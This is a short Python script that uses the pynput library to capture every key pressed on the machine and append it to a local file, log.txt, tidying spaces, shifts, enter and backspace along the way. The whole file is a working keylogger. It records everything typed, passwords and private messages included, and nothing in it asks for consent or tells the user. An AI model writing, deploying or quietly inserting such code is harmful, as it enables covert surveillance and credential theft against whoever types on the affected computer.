from pynput.keyboard import Listener

def write_to_file(key):
    letter = str(key)

    #replace '' in output
    letter =letter.replace("'","")

    #replace space
    if letter == "Key.space":
        letter = ' '
    
    #replace left shift
    if letter == "Key.shift":
        letter = ''
    
    #replace right shift
    if letter == "Key.shift_r":
        letter = ''
    
    #replace enter
    if letter == "Key.enter":
        letter = '\n'
    
    #for backspace
    if letter == "Key.backspace":
        with open("log.txt", 'rb+') as f:
            f.seek(0, 2)  # move to end of file
            size = f.tell()
            if size > 0:
                f.seek(size - 1)
                f.truncate()
        return  # don't continue to write this key

    with open("log.txt", 'a') as f:
        f.write(letter)

#listen to your keyboard

with Listener(on_press=write_to_file) as l:
    l.join()